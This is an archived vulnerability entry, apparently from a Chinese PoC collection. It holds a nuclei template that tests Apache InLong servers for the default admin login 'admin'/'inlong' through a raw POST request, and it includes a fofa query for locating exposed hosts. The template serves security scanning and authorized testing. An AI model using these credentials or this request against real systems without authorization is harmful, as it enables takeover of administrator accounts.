---
title: 'apache-inlong-default-login: Apache InLong - Default Login'
cve: ''
severity: 高危
type: ''
vendor: apache
product: Apache InLong
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/apache-inlong-default-login.yaml
biupoc_url: https://poc.biu.life/ti/_Fl-l63xH5hyx1xkratRjbqtxl8bhC00CtwcfsjGvYH8DEc_-r6IAzypOf0RB4CDIQ4uAB8j1OSxT0PdSKuEXustQHANLSY
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/apache-inlong-default-login.yaml
- https://inlong.apache.org/docs/1.12.0/user_guide/dashboard_usage/
- https://inlong.apache.org/docs/2.0.0/user_guide/dashboard_usage/
- https://github.com/apache/inlong/issues/3680
- https://inlong.apache.org/docs/1.5.0/user_guide/command_line_tools/
- https://github.com/apache/incubator-inlong/blob/master/docker/docker-compose/README.md
---

# apache-inlong-default-login: Apache InLong - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_Fl-l63xH5hyx1xkratRjbqtxl8bhC00CtwcfsjGvYH8DEc_-r6IAzypOf0RB4CDIQ4uAB8j1OSxT0PdSKuEXustQHANLSY) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Apache InLong
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Apache InLong server enables default admin credentials. An attacker can execute unauthorized operations.

## PoC

```yaml
id: apache-inlong-default-login

info:
  name: Apache InLong - Default Login
  author: icarot
  severity: high
  description: |
    Apache InLong server enables default admin credentials. An attacker can execute unauthorized operations.
  reference:
    - https://github.com/apache/inlong/
  classification:
    cpe: cpe:2.3:a:apache:inlong:1.13.0:*:*:*:*:*:*:*
  metadata:
    max-request: 1
    vendor: apache
    product: inlong
    fofa-query: icon_hash="1155196680"
  tags: apache,inlong,default-login,misconfig,vuln

variables:
  username: admin
  password: inlong

http:
  - raw:
      - |
        POST /inlong/manager/api/anno/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"username":"{{username}}","password":"{{password}}"}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"success":true'
          - '"errMsg":null'
          - '"data":true'
        condition: and

      - type: word
        part: content_type
        words:
          - 'application/json'

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100f0db979922b8904ba1bc196b46a6f24f1ac6f03e364dcf12e167c522d56ba0e1022100e180b45c627483dc99e47d883e874d0f0c6fc3d854669e25bf466d67e68541c4:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_apache-inlong-default-login-apache-inlong-default-login.yaml`](../../pocs/2025/2025_apache-inlong-default-login-apache-inlong-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/apache-inlong-default-login.yaml
- https://inlong.apache.org/docs/1.12.0/user_guide/dashboard_usage/
- https://inlong.apache.org/docs/2.0.0/user_guide/dashboard_usage/
- https://github.com/apache/inlong/issues/3680
- https://inlong.apache.org/docs/1.5.0/user_guide/command_line_tools/
- https://github.com/apache/incubator-inlong/blob/master/docker/docker-compose/README.md
